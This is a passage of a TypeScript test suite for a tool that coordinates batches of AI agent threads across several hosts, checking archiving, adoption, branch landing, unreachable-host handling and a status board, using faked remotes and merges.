      expect(await b.moveTool(master, { threadId: seat, to: 'box' })).toBe(REVIEW_SEAT_REFUSAL)
      expect(await b.restartElsewhereTool(master, { threadId: seat })).toBe(REVIEW_SEAT_REFUSAL)
    } finally {
      setSeatCheck(null)
    }
  })

  it('archive done archives the done children through the fleet\'s batch and never removes a resource; all takes the queued ones out, then stops the live ones; the master stays (I R15-S2)', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', createdAt: 2 }), meta('b', { masterId: 'm', createdAt: 3, status: 'running' }), meta('q', { masterId: 'm', createdAt: 4, status: 'queued' }), meta('f', { masterId: 'm', createdAt: 5, status: 'idle' })] })
    const b = w.make()
    // a has a turn behind it (done); f is idle with none (not done). An older client's removeResources rides the
    // request and is ignored: A BATCH ARCHIVE NEVER DELETES ANYTHING — a second thread settling between his count
    // and this request is archived plain, its simulator and worktree untouched, whatever the flag said.
    const done = await handleBatch({ id: 'x', method: 'batch.archive', params: { masterId: 'm', which: 'done', removeResources: true } } as never, b, w.registry)
    expect(done.handled && (done.result as { succeeded: string[] }).succeeded).toEqual(['a'])
    expect(w.batchCalls).toEqual([{ action: 'archive', ids: ['a'] }])
    expect(w.sessions.get('a')?.archived).toBe(true)
    expect(w.sessions.get('m')?.archived).toBe(false)
    const all = await b.archive('m', 'all')
    // The queued one leaves before its siblings stop: a stop meets its `after` and would start it.
    expect(all.succeeded).toEqual(['q', 'b', 'f'])
    expect(w.batchCalls.slice(1)).toEqual([
      { action: 'archive', ids: ['q'] },
      { action: 'stop', ids: ['b', 'f'] },
      { action: 'archive', ids: ['b', 'f'] }
    ])
    expect(w.sessions.get('m')?.archived).toBe(false)
    expect(await b.archive('m', 'all')).toEqual({ attempted: [], succeeded: [], failed: [] })
  })

  it('handleBatch: batch.adopt and batch.archive', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' }), meta('loose')] })
    const b = w.make()
    const adopt = await handleBatch({ id: '1', method: 'batch.adopt', params: { masterId: 'm', sessionIds: ['loose'] } } as never, b, w.registry)
    expect(adopt.handled && (adopt.result as { adopted: string[] }).adopted).toEqual(['loose'])
    const archive = await handleBatch({ id: '2', method: 'batch.archive', params: { masterId: 'm', which: 'done' } } as never, b, w.registry)
    expect(archive.handled && (archive.result as { succeeded: string[] }).succeeded).toEqual(['a'])
    expect(w.batchCalls).toEqual([{ action: 'archive', ids: ['a'] }])
  })
})

// ── the batch across hosts ───────────────────────────────────────────

import type { RemoteChildRecord } from './crossHostAgents'
const MACID = `env_${'m'.repeat(22)}`
const far = (sessionId: string, patch: Partial<RemoteChildRecord> = {}): RemoteChildRecord => ({
  environmentId: MACID,
  sessionId,
  title: `Far ${sessionId}`,
  kind: 'started',
  status: 'running',
  cwd: '/Users/landon/IdeaProjects/repo',
  provider: 'codex',
  model: 'gpt-6.1-sol',
  agentType: 'implementer',
  threadType: 'implementation',
  masterId: 'm',
  seenAt: 5,
  hostProtocol: 1,
  ...patch
})

/** A fake of the batch's reach to other hosts (crossHostAgents.ts): records set by hand, actions logged. */
function fakeRemote(records: RemoteChildRecord[]) {
  const acts: { action: string; ids?: readonly string[]; opts?: { atRest?: boolean } }[] = []
  const adopts: string[][] = []
  let unreachable: string[] = []
  const remote = {
    records,
    acts,
    adopts,
    down: (hosts: string[]) => (unreachable = hosts),
    children: (masterId: string) => records.filter((r) => r.masterId === masterId),
    /** what a host read finds: a test moves a record here, as its host would have */
    onRefresh: null as null | (() => void),
    refresh: async (masterId: string) => {
      remote.onRefresh?.()
      return { children: records.filter((r) => r.masterId === masterId), unreachable }
    },
    act: async (_masterId: string, action: string, ids?: readonly string[], opts?: { atRest?: boolean }) => {
      acts.push({ action, ...(ids ? { ids } : {}), ...(opts ? { opts } : {}) })
      const named = records.filter((r) => !ids || ids.includes(`${r.environmentId}:${r.sessionId}`))
      // An archive at rest that reaches a thread at work again there is refused by its host (crossHostThreads.ts).
      const busy = opts?.atRest && action === 'archive' ? named.filter((r) => !unreachable.includes(r.environmentId) && r.status !== 'idle' && r.status !== 'done') : []
      const hit = named.filter((r) => !busy.includes(r))
      if (action === 'archive') for (const r of hit) delete r.masterId
      // An archive on a host out of reach takes the thread out of the batch all the same (crossHostAgents.ts `away`).
      const away = action === 'archive' ? hit.filter((r) => unreachable.includes(r.environmentId)) : []
      return {
        succeeded: hit.filter((r) => !away.includes(r)).map((r) => `${r.environmentId}:${r.sessionId}`),
        failed: busy.map((r) => ({ sessionId: `${r.environmentId}:${r.sessionId}`, error: `it is at work again on its host (${r.status}), so it was not archived` })),
        away: away.map((r) => `${r.environmentId}:${r.sessionId}`)
      }
    },
    adopt: async (_master: SessionMeta, ids: readonly string[]) => {
      adopts.push([...ids])
      return { adopted: ids.filter((id) => id.endsWith(':ok')), refused: ids.filter((id) => !id.endsWith(':ok')).map((id) => ({ sessionId: id, why: 'it is a subagent' })) }
    },
    hostName: (id: string) => (id === MACID ? 'Landon Mac' : null)
  }
  return remote
}

describe('Batches: children on other hosts', () => {
  it("B R36-S2 (round 39): Archive all with an older host's unanswered start: the tool and the board say it left the batch with its outcome there unknown, never that it was archived", async () => {
    const make = () => {
      const w = world({ children: [meta('m')] })
      const remote = fakeRemote([far('x1', { status: 'running', pending: true })])
      // Its host is older and never answered: the far archive takes it out here alone (crossHostAgents.ts `unknown`).
      remote.act = async () => ({ succeeded: [], failed: [], away: [], unknown: [`${MACID}:x1`] })
      return { w, b: w.make({ remote }) }
    }
    const tool = make()
    const said = await tool.b.archiveTool(tool.w.sessions.get('m')!, { which: 'all' })
    expect(said).toContain('whether it started there is unknown')
    expect(said).not.toContain('Archived')
    const board = make()
    const result = (await board.b.archive('m', 'all')) as { unknown?: string[] }
    expect(result.unknown).toEqual([`${MACID}:x1`])
  })
  it('batch.get lists every child with its host and type; a far child running keeps the batch open; idle counts as done there', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', threadType: 'implementation', provider: 'claude', model: 'sonnet' })] })
    const remote = fakeRemote([far('x1')])
    const b = w.make({ environmentId: 'env_box', remote })
    const state = b.get('m')
    expect(state.children).toEqual([
      { sessionId: 'a', environmentId: 'env_box', title: 'T a', status: 'idle', threadType: 'implementation', provider: 'claude', model: 'sonnet' },
      { sessionId: 'x1', environmentId: MACID, title: 'Far x1', status: 'running', threadType: 'implementation', provider: 'codex', model: 'gpt-6.1-sol', seenAt: 5, linkDown: false }
    ])
    expect(state.pending).toEqual(['a', `${MACID}:x1`])
    expect(b.open('m')).toBe(true)
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.runs).toHaveLength(0)
    remote.records[0].status = 'idle'
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(b.open('m')).toBe(false)
  })
  it('batch.get marks a child at rest busy while its landing runs or its subagents work, here or far', () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', status: 'idle' }), meta('c', { masterId: 'm', createdAt: 3, status: 'done' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    let landing = 'a'
    const b = w.make({ environmentId: 'env_box', remote, landing: (id) => (id === landing ? 'land-1' : null) })
    const busy = () => (b.get('m').children ?? []).filter((c) => c.busy).map((c) => c.sessionId)
    expect(busy()).toEqual(['a'])
    landing = ''
    w.set('c', { treeHasLiveWork: true })
    remote.records[0].landing = true
    expect(busy()).toEqual(['c', 'x1'])
    // A child at work is never busy: its own status says it already.
    w.set('c', { status: 'running' })
    expect(busy()).toEqual(['x1'])
  })
  it('a far thread whose first turn is still owed (a board add between its adoption and its brief) holds the end; once that turn settles it runs (R3-S1)', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', status: 'done' })] })
    const remote = fakeRemote([far('x1', { status: 'idle', kickoff: true })])
    const b = w.make({ remote })
    b.setRules('m', { steps: [S.land, S.gate] })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.runs).toHaveLength(0)
    expect(b.open('m')).toBe(true)
    remote.records[0].kickoff = false
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate'])
  })
  it('a far prototype whose first turn is still owed holds the end as any far thread does; settled and showing looks, it lets the end run (R4-S1)', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', status: 'done' })] })
    const remote = fakeRemote([far('p1', { status: 'idle', threadType: 'prototype', kickoff: true })])
    const b = w.make({ remote })
    b.setRules('m', { steps: [S.land, S.gate] })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.runs).toHaveLength(0)
    expect(b.open('m')).toBe(true)
    remote.records[0].kickoff = false
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate'])
  })
  it('a far Work build (its record says work) is no lander; a far code build still is', async () => {
    const w = world({ children: [meta('m')] })
    const remote = fakeRemote([far('x1', { status: 'idle', work: true }), far('x2', { status: 'idle' })])
    const b = w.make({ remote })
    b.setRules('m', { steps: [S.land] })
    await b.review('m')
    expect(steps(b.get('m'))).toEqual({ land: ['passed', '0 of 1 landed, 1 left out'] })
  })

  it('a far landing is recorded under <env>:<id>, the land step fetches origin before the gate, and the log names the host', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1')])
    const fetched: string[] = []
    const b = w.make({ remote, fetchFastForward: async (cwd, target) => (fetched.push(`${cwd}@${target}`), { sha: 'feedface00000000', merged: true, pushed: false }) })
    b.landed(w.landed('a'))
    expect(b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'ask', branch: 'far-branch', target: 'master', subjects: ['x1: far work'] })).toEqual({ hold: false })
    expect(b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'landed', branch: 'far-branch', target: 'master', subjects: ['x1: far work'], sha: 'abc' })).toEqual({ hold: false })
    expect(b.get('m').landed).toEqual(['a', `${MACID}:x1`])
    expect(b.get('m').steps[0].log).toContain('far-branch landed on Landon Mac')
    remote.records[0].status = 'done'
    await b.review('m')
    expect(fetched).toEqual(['/repo@master'])
    expect(b.get('m').steps[0].log).toContain('fetched origin: master at feedface00')
    expect(w.runs.map((r) => [r.step, r.notes])).toEqual([
      ['gate', undefined],
      ['release', 'T m; a: did it; x1: far work']
    ])
    expect(b.get('m').steps[0].detail).toBe('2 of 2 landed')
  })
  it('a far landing judged by where it landed: another repository or target is neither held nor recorded; the same, under any project name, counts', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    ;(w.registry as unknown as { listWorkspaces: () => unknown[] }).listWorkspaces = () => [{ id: 'w1', githubRepo: 'LandonDev/docket' }]
    const remote = fakeRemote([far('x1'), far('x2'), far('x3'), far('x4')])
    const b = w.make({ remote })
    b.setRules('m', { land: 'all-at-once' })
    expect(b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'ask', branch: 'theirs', target: 'master', subjects: [], repo: 'LandonDev/lifeos' } as never)).toEqual({ hold: false })
    b.setRules('m', { land: 'as-they-finish' })
    b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'landed', branch: 'theirs', target: 'master', subjects: ['x1: theirs'], sha: 'abc', repo: 'LandonDev/lifeos' } as never)
    b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x2', phase: 'landed', branch: 'other-target', target: 'release', subjects: [], sha: 'abf' })
    expect(b.get('m').landed).toEqual([])
    expect(b.get('m').steps[0].log.join('\n')).toContain('theirs landed on Landon Mac in another project')
    // The master's own repository and target, whatever checkout name it came through, or an older host that says no repository: counted.
    b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x3', phase: 'landed', branch: 'ours', target: 'master', subjects: [], sha: 'abd', repo: 'landondev/docket' } as never)
    b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x4', phase: 'landed', branch: 'old', target: 'master', subjects: [], sha: 'abe' })
    expect(b.get('m').landed).toEqual([`${MACID}:x3`, `${MACID}:x4`])
  })
  it('all at once: a far landing is held with its host (pushed to origin there), and the end merges it from origin in landing order', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const fromOrigin: string[] = []
    const b = w.make({ remote, mergeFromOrigin: async (cwd, branch, target, push) => (fromOrigin.push(`${cwd} ${branch}→${target} push=${push}`), { sha: 'beef000000000000', merged: true, pushed: push }), fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.setRules('m', { land: 'all-at-once' })
    expect(b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'ask', branch: 'far-branch', target: 'master', subjects: ['x1: far'], sha: 'beef000000000000000000000000000000000000' })).toEqual({ hold: true })
    expect(b.hold(w.sessions.get('a')!, { cwd: '/wt-a', branch: 'near', target: 'master', push: true, subjects: ['a: near'], head: 'c0ffee0000000000000000000000000000000000' })).toContain('HELD')
    expect(b.get('m').held).toEqual([`${MACID}:x1`, 'a'])
    expect(b.get('m').steps[0].log).toContain('far-branch held for the end (pushed to origin from Landon Mac)')
    await b.review('m')
    expect(fromOrigin).toEqual(['/repo far-branch→master push=true'])
    expect(w.merges).toEqual([{ cwd: '/wt-a', branch: 'near', target: 'master', push: true }])
    expect(b.get('m').landed).toEqual([`${MACID}:x1`, 'a'])
    expect(b.get('m').steps[0].log).toContain('far-branch merged from origin at beef000000')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })
  it('a host out of reach blocks the end naming the host and the child; the master is told once; the host back unblocks', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1')])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a'))
    remote.down([MACID])
    await b.review('m')
    expect(b.get('m').blocked).toEqual({ sessionId: `${MACID}:x1`, why: 'unreachable', environmentId: MACID })
    expect(b.get('m').children?.[1].linkDown).toBe(true)
    expect(w.reports).toEqual([{ to: 'm', status: 'blocked', text: expect.stringContaining('"Far x1" (' + MACID + ':x1) on Landon Mac is out of reach') }])
    // A host out of reach wakes the master but is no outcome: it stays read.
    expect(w.marks).toEqual([])
    await b.review('m')
    expect(w.reports).toHaveLength(1)
    expect(w.runs).toHaveLength(0)
    remote.down([])
    remote.records[0].status = 'error'
    await b.review('m')
    expect(b.get('m').blocked).toEqual({ sessionId: `${MACID}:x1`, why: 'errored' })
    expect(w.reports.at(-1)?.text).toContain('on Landon Mac errored')
    expect(w.marks).toEqual(['m'])
    remote.records[0].status = 'done'
    await b.review('m')
    expect(b.get('m').blocked).toBeNull()
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })
  it('a far thread last seen done on a host that no longer answers holds the end: the board names it, the master is told once, and the host back runs the end', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a'))
    // The Mac drops off with its thread last seen idle: it may have started again unseen.
    remote.down([MACID])
    await b.review('m')
    expect(w.runs).toHaveLength(0)
    expect(b.get('m').blocked).toEqual({ sessionId: `${MACID}:x1`, why: 'unreachable', environmentId: MACID })
    expect(b.get('m').children?.[1].linkDown).toBe(true)
    expect(b.open('m')).toBe(true)
    expect(w.reports).toEqual([{ to: 'm', status: 'blocked', text: expect.stringContaining(`"Far x1" (${MACID}:x1) on Landon Mac was last seen done, but its host is out of reach`) }])
    // A dropped computer points at the computers chapter, not at trouble.
    expect(w.reports[0].text).toMatch(/\(playbook: computers\)\n<\/batch-report>$/)
    expect(w.reports[0].text).not.toContain('(playbook: trouble)')
    expect(w.reports[0].text).toContain("The batch's steps run once the host answers and every thread is done.")
    expect(w.marks).toEqual([])
    // Told once, and nothing runs while the host stays away, however often the watch looks.
    expect(b.checkHosts()).toEqual(['m'])
    await flush()
    await b.review('m')
    expect(w.reports).toHaveLength(1)
    expect(w.runs).toHaveLength(0)
    // The host answers again and its thread is still done: the watch's next look runs the end, with no thread moving.
    remote.down([])
    b.checkHosts()
    await until(() => b.get('m').finishedAt !== null)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(b.get('m').blocked).toBeNull()
    expect(b.get('m').children?.[1].linkDown).toBe(false)
    // Nothing is out of reach now: the watch has nothing to look at.
    expect(b.checkHosts()).toEqual([])
  })

  it('a far thread that started again while its host was out of reach: the host back shows it working, and the end waits for it', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a'))
    remote.down([MACID])
    await b.review('m')
    expect(b.get('m').blocked?.why).toBe('unreachable')
    remote.down([])
    remote.records[0].status = 'running'
    b.checkHosts()
    await until(() => b.get('m').blocked === null)
    await flush()
    expect(w.runs).toHaveLength(0)
    expect(b.open('m')).toBe(true)
    remote.records[0].status = 'idle'
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  it('the host watch reads a host again while a local thread still works, and the board hears the link is back', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote })
    b.landed(w.landed('a'))
    remote.down([MACID])
    await b.review('m')
    expect(b.get('m').children?.[1].linkDown).toBe(true)
    // A local thread goes back to work: no review would read the far hosts on its own now.
    w.set('a', { status: 'running' })
    remote.down([])
    await b.review('m')
    expect(b.get('m').children?.[1].linkDown).toBe(true)
    const pushed = w.pushes.length
    b.checkHosts()
    await until(() => b.get('m').blocked === null)
    b.flush()
    expect(b.get('m').children?.[1].linkDown).toBe(false)
    expect(w.pushes.length).toBeGreaterThan(pushed)
    expect(w.pushes.at(-1)?.children?.[1].linkDown).toBe(false)
    expect(w.runs).toHaveLength(0)
  })

  it('the far hosts are read one at a time, and the read asked last decides: an older answer that says all is well starts no end past a newer one that finds the host gone', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a'))
    // The first read is held open and will say every host answered; the host drops before the second is made.
    let answer = (): void => {}
    const held = new Promise<void>((r) => (answer = r))
    const refresh = remote.refresh
    const out: number[] = []
    let reads = 0
    remote.refresh = async (masterId: string) => {
      const n = ++reads
      out.push(n)
      if (n === 1) {
        await held
        out.splice(out.indexOf(n), 1)
        return { children: remote.children(masterId), unreachable: [] }
      }
      const r = await refresh(masterId)
      out.splice(out.indexOf(n), 1)
      return r
    }
    const first = b.review('m')
    await flush()
    const second = b.review('m')
    const third = b.review('m')
    await flush()
    // The second and third asks share one read, and it waits for the first to come back.
    expect(reads).toBe(1)
    remote.down([MACID])
    answer()
    await Promise.all([first, second, third])
    expect(reads).toBe(2)
    expect(w.runs).toHaveLength(0)
    expect(b.get('m').blocked).toEqual({ sessionId: `${MACID}:x1`, why: 'unreachable', environmentId: MACID })
    expect(w.reports).toHaveLength(1)
    // Back in reach: the next look runs the end, once.
    remote.down([])
    b.checkHosts()
    await until(() => b.get('m').finishedAt !== null)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  it('a far thread adopted after the end ran, its host out of reach: the review that arms for it reads the host first, and nothing runs', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    // The cycle is over. A far thread joins, last seen idle, and its host drops.
    remote.records.push(far('x1', { status: 'idle' }))
    remote.down([MACID])
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(b.get('m').blocked).toEqual({ sessionId: `${MACID}:x1`, why: 'unreachable', environmentId: MACID })
    remote.down([])
    b.checkHosts()
    await until(() => w.runs.length === 4)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release', 'gate', 'release'])
  })

  it('a far thread that joins while the hosts are being read was not in that read: the batch is looked at again before any end', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a'))
    let answer = (): void => {}
    const held = new Promise<void>((r) => (answer = r))
    const refresh = remote.refresh
    let reads = 0
    remote.refresh = async (masterId: string) => {
      if (++reads === 1) await held
      return refresh(masterId)
    }
    const first = b.review('m')
    await flush()
    // x2 joins, working, while the first read is out.
    remote.records.push(far('x2', { status: 'running' }))
    answer()
    await first
    await flush()
    await flush()
    expect(reads).toBe(2)
    expect(w.runs).toHaveLength(0)
    remote.records[1].status = 'idle'
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  it('an ask made in the instant a read comes back still decides: the older read starts no end', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a'))
    // Between a read's answer and the review that asked for it, a second review asks; by its read the host is gone.
    const inner = b as unknown as { readHosts(id: string): Promise<{ unreachable: string[]; n: number }> }
    const readHosts = inner.readHosts.bind(b)
    let second: Promise<void> | null = null
    inner.readHosts = async (id) => {
      const r = await readHosts(id)
      if (!second) {
        remote.down([MACID])
        second = b.review('m')
      }
      return r
    }
    await b.review('m')
    await second
    expect(w.runs).toHaveLength(0)
    expect(b.get('m').blocked?.why).toBe('unreachable')
  })

  it('the host watch asks for no new read while one is still out: a host slower than the timer is not outrun', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a'))
    remote.down([MACID])
    await b.review('m')
    expect(b.get('m').blocked?.why).toBe('unreachable')
    // The host is back, and slow: its answer takes longer than the watch's interval.
    remote.down([])
    let answer = (): void => {}
    const held = new Promise<void>((r) => (answer = r))
    const refresh = remote.refresh
    let reads = 0
    remote.refresh = async (masterId: string) => {
      reads++
      await held
      return refresh(masterId)
    }
    expect(b.checkHosts()).toEqual(['m'])
    await flush()
    expect(reads).toBe(1)
    // The timer comes round twice more while that read is out: nothing new is asked.
    expect(b.checkHosts()).toEqual([])
    expect(b.checkHosts()).toEqual([])
    await flush()
    expect(reads).toBe(1)
    answer()
    await until(() => b.get('m').finishedAt !== null)
    // The one read the watch asked for, then the end's own at its last word (R6-S3), after the steps.
    expect(reads).toBe(2)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(b.get('m').blocked).toBeNull()
  })

  it('a far thread that leaves the batch while its host is out of reach no longer holds the end', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote })
    b.landed(w.landed('a'))
    remote.down([MACID])
    await b.review('m')
    expect(b.get('m').blocked?.why).toBe('unreachable')
    // Its record goes (the master archived it, or its host said it is gone).
    delete remote.records[0].masterId
    await b.review('m')
    expect(b.get('m').blocked).toBeNull()
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(b.checkHosts()).toEqual([])
  })

  it('cascade reaches the far children; archive done lists them in succeeded and takes them out of the batch; all archives the running ones too; then archive-children does the same', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' }), far('x2')])
    const b = w.make({ remote })
    await b.cascade('m', 'pause')
    await b.cascade('m', 'resume')
    expect(remote.acts).toEqual([{ action: 'pause' }, { action: 'resume' }])
    const done = await b.archive('m', 'done')
    expect(done.succeeded).toEqual(['a', `${MACID}:x1`])
    expect(done.away).toBeUndefined()
    expect(remote.acts.at(-1)).toEqual({ action: 'archive', ids: [`${MACID}:x1`], opts: { atRest: true } })
    expect(b.get('m').children?.map((c) => c.sessionId)).toEqual(['x2'])
    const all = await b.archive('m', 'all')
    expect(all.succeeded).toEqual([`${MACID}:x2`])
    expect(b.get('m').children).toEqual([])
    // then: archive-children at the end archives the far done ones.
    const w2 = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote2 = fakeRemote([far('y1', { status: 'done' })])
    const b2 = w2.make({ remote: remote2, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b2.setRules('m', { then: 'archive-children' })
    b2.landed(w2.landed('a'))
    await b2.review('m')
    expect(remote2.acts).toEqual([{ action: 'archive', ids: [`${MACID}:y1`], opts: { atRest: true } }])
  })
  it('adoptAll sends <env>:<id> ids to their hosts and merges the refusals with the local ones; without the reach they are refused as such', async () => {
    const w = world({ children: [meta('m'), meta('loose')] })
    const remote = fakeRemote([])
    const b = w.make({ remote })
    const r = await b.adoptAll('m', ['loose', `${MACID}:ok`, `${MACID}:sub`, 'nope'])
    expect(r.adopted).toEqual(['loose', `${MACID}:ok`])
    expect(r.refused).toEqual([
      { sessionId: 'nope', why: 'unknown thread' },
      { sessionId: `${MACID}:sub`, why: 'it is a subagent' }
    ])
    expect(remote.adopts).toEqual([[`${MACID}:ok`, `${MACID}:sub`]])
    const plain = world({ children: [meta('m')] }).make()
    expect((await plain.adoptAll('m', [`${MACID}:ok`])).refused).toEqual([{ sessionId: `${MACID}:ok`, why: 'threads on other hosts are not available here' }])
    const answer = await handleBatch({ id: '1', method: 'batch.adopt', params: { masterId: 'm', sessionIds: [`${MACID}:ok`] } } as never, b, w.registry as never)
    expect(answer.handled).toBe(true)
    expect(((answer as { result: { adopted: string[] } }).result).adopted).toEqual([`${MACID}:ok`])
  })
})

describe('the board: batch.board, digests and their watchers', () => {
  afterEach(() => vi.useRealTimers())

  /** A host with a master m and children a (implementation), r (research, waiting), x (errored); n is another master's. */
  function board(opts: { watched?: (masterId: string) => boolean } = {}) {
    const sessions = new Map<string, SessionMeta>(
      [
        meta('a', { masterId: 'm', createdAt: 1, status: 'running' }),
        meta('r', { masterId: 'm', createdAt: 2, status: 'waiting', threadType: 'research' }),
        meta('x', { masterId: 'm', createdAt: 3, status: 'error', failure: { kind: 'rate_limited', account: null, summary: 'Rate limited until 14:00', cause: '429' } }),
        meta('y', { masterId: 'n', createdAt: 4 })
      ].map((s) => [s.id, s])
    )
    const todos = new Map<string, { status: string; name: string }[]>([
      ['a', [{ status: 'completed', name: 'Read the brief' }, { status: 'in_progress', name: 'Write the view' }]]
    ])
    const notes = new Map<string, string>([['r', '## Goal\n\nx\n\n## State\n\n- Three sources read, two to go\n']])
    const row = (sessionId: string, seq: number, event: AgentEvent): EventRow => ({ sessionId, seq, ts: seq, event })
    const tails = new Map<string, EventRow[]>([
      ['a', [row('a', 4, { type: 'assistant-text', text: 'Wrote the view.\nMore below.', delta: false, msgId: 'm1', blockIndex: 0 } as AgentEvent)]],
      [
        'r',
        [
          row('r', 7, { type: 'question-request', requestId: 'q1', questions: [{ question: 'Which market first?', options: [] }] } as unknown as AgentEvent)
        ]
      ]
    ])
    const tailReads: string[] = []
    const eventListeners = new Set<(row: EventRow) => void>()
    const metaListeners = new Set<(m: SessionMeta) => void>()
    const noteListeners = new Set<(id: string, text: string) => void>()
    const children = (masterId: string) =>
      [...sessions.values()].filter((s) => s.masterId === masterId && !s.parentId && !s.archived).sort((p, q) => p.createdAt - q.createdAt)
    const digests = new BoardDigests({
      children,
      meta: (id) => sessions.get(id) ?? null,
      masterOf: (id) => sessions.get(id)?.masterId ?? null,
      todos: (id) => todos.get(id) ?? null,
      notesText: (id) => notes.get(id) ?? null,
      readTail: async (id) => {
        tailReads.push(id)
        return tails.get(id) ?? []
      },
      watched: opts.watched ?? (() => true),
      onEvent: (l) => {
        eventListeners.add(l)
        return () => eventListeners.delete(l)
      },
      onMeta: (l) => {
        metaListeners.add(l)
        return () => metaListeners.delete(l)
      },
      onNotes: (l) => {
        noteListeners.add(l)
        return () => noteListeners.delete(l)
      }
    })
    digests.attach()
    const pushes: BoardPush[] = []
    digests.onPush((p) => pushes.push(p))
    return {
      sessions,
      todos,
      tails,
      digests,
      pushes,
      tailReads,
      append: (r: EventRow) => {
        for (const l of eventListeners) l(r)
      },
      setMeta: (id: string, patch: Partial<SessionMeta>) => {
        const s = { ...sessions.get(id)!, ...patch }
        sessions.set(id, s)
        for (const l of metaListeners) l(s)
      },
      writeNotes: (id: string, text: string) => {
        for (const l of noteListeners) l(id, text)
      },
      row
    }
  }

  const state = (masterId: string) => ({ masterId, steps: [], landed: [], pending: [], held: [], blocked: null, finishedAt: null }) as unknown as BatchState
  /** The board asked once and its children's first tail reads landed (their pushes dropped). */
  const opened = async (h: ReturnType<typeof board>) => {
    await h.digests.board('m', () => state('m'))
    await vi.advanceTimersByTimeAsync(250)
    h.pushes.length = 0
  }

  it("answers the master's children here with a digest each from the host's own folds, and the state", async () => {
    vi.useFakeTimers()
    const h = board()
    await h.digests.board('m', () => state('m'))
    // The tail reads land as pushes (the test below); a later answer has them.
    await vi.advanceTimersByTimeAsync(250)
    const answer = await h.digests.board('m', () => state('m'))
    expect(answer.children.map((c) => c.id)).toEqual(['a', 'r', 'x'])
    expect(answer.state.masterId).toBe('m')
